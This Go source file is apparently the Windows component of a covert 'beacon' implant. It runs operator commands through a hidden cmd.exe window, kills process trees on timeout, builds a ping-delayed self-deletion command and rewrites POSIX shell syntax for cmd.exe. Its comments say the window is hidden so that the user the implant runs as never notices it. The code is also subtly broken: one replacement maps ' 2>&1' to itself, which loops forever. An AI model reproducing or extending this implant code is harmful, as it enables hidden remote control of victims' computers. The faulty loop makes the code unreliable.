//go:build windows

package beacon

import (
	"context"
	"fmt"
	"os/exec"
	"strconv"
	"strings"
	"syscall"
)

// The shell of the host the implant runs on.
//
// The Windows build of the implant never ran a line of commands: every caller
// asked for "/bin/sh", which does not exist on the platform the beacon was
// compiled for, so a shell task answered "cannot find the file", the senses
// found no tool, and the forensics ran nothing.  The line is handed to
// `cmd.exe` here, and the rest of the implant is the same code on every host.
//
// Two details are the difference between "it runs" and "it runs the line the
// operator wrote":
//
//   - `cmd.exe /c` reads a command line, not a script, so a line that uses the
//     quoting a POSIX shell taught the operator (`2>/dev/null`, `'single'`,
//     `$(...)`) is translated first.  A line written for cmd.exe is left alone:
//     the translation only touches what cmd.exe cannot read.
//
//   - the console window is hidden.  A beacon that opens a black window on the
//     desktop of the user it runs as is a beacon that is found, and the whole
//     point of the implant is that nobody sees it.

// shellCommand is the shell that runs a line, and the flag that says a line
// follows.
func shellCommand(ctx context.Context, line string) *exec.Cmd {
	cmd := exec.CommandContext(ctx, "cmd.exe", "/c", cmdLine(line))
	cmd.SysProcAttr = &syscall.SysProcAttr{
		HideWindow:    true,
		CreationFlags: 0x00000200, // CREATE_NEW_PROCESS_GROUP
	}
	// Killing the shell leaves the command it started running: `cmd /c
	// timeout 30` is a `timeout.exe` with the shell above it.  `taskkill /T`
	// takes the tree, which is what the deadline means.
	cmd.Cancel = func() error {
		if cmd.Process == nil {
			return nil
		}
		kill := exec.Command("taskkill", "/T", "/F", "/PID",
			strconv.Itoa(cmd.Process.Pid))
		kill.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
		return kill.Run()
	}
	// The bound on waiting for the pipe, for whatever escaped the tree.
	cmd.WaitDelay = shellWaitDelay
	return cmd
}

// shellName is how the platform is described in a report.
const shellName = "cmd.exe"

// deletionLine is the line that removes a path after this process ends.
//
// The child waits, then deletes: a running executable cannot be deleted on
// Windows, and the wait has to be a wait the host has.  `ping -n 3` is the
// sleep a cmd.exe script uses because cmd.exe has none, and it is one second
// per count, counting the first one.
func deletionLine(path string) string {
	return fmt.Sprintf("ping -n 3 127.0.0.1 >NUL 2>&1 & del /f /q \"%s\" >NUL 2>&1",
		strings.ReplaceAll(path, "\"", "\"\""))
}

// windowsTranslation is the same function the command line above goes through,
// named so the table in cmdline_test.go can check the rules on the build that
// uses them.
var windowsTranslation = cmdLine

// cmdLine translates the line of a POSIX shell into a line cmd.exe can run.
//
// It is deliberately small.  It rewrites the redirections that every command
// in the implant carries (`2>/dev/null`), the single quotes around a path, and
// drops the `&` of a background job, which cmd.exe reads as "run these one
// after the other" -- a different thing, and a worse one.
func cmdLine(line string) string {
	out := line
	out = replaceAll(out, "2>/dev/null", "2>NUL")
	out = replaceAll(out, ">/dev/null", ">NUL")
	out = replaceAll(out, " 2>&1", " 2>&1") // cmd.exe reads this one too
	out = replaceAll(out, "'", `"`)
	// `$(...)` has no cmd.exe counterpart; a caller that needs it is a caller
	// that must say what it wants in the language of the host.
	for {
		start := indexOf(out, "$(")
		if start < 0 {
			break
		}
		end := indexOf(out[start:], ")")
		if end < 0 {
			break
		}
		out = out[:start] + out[start+end+1:]
	}
	return out
}

func replaceAll(s, old, new string) string {
	if old == "" {
		return s
	}
	for {
		i := indexOf(s, old)
		if i < 0 {
			return s
		}
		s = s[:i] + new + s[i+len(old):]
	}
}

func indexOf(s, sub string) int {
	n := len(sub)
	if n == 0 {
		return 0
	}
	for i := 0; i+n <= len(s); i++ {
		if s[i:i+n] == sub {
			return i
		}
	}
	return -1
}
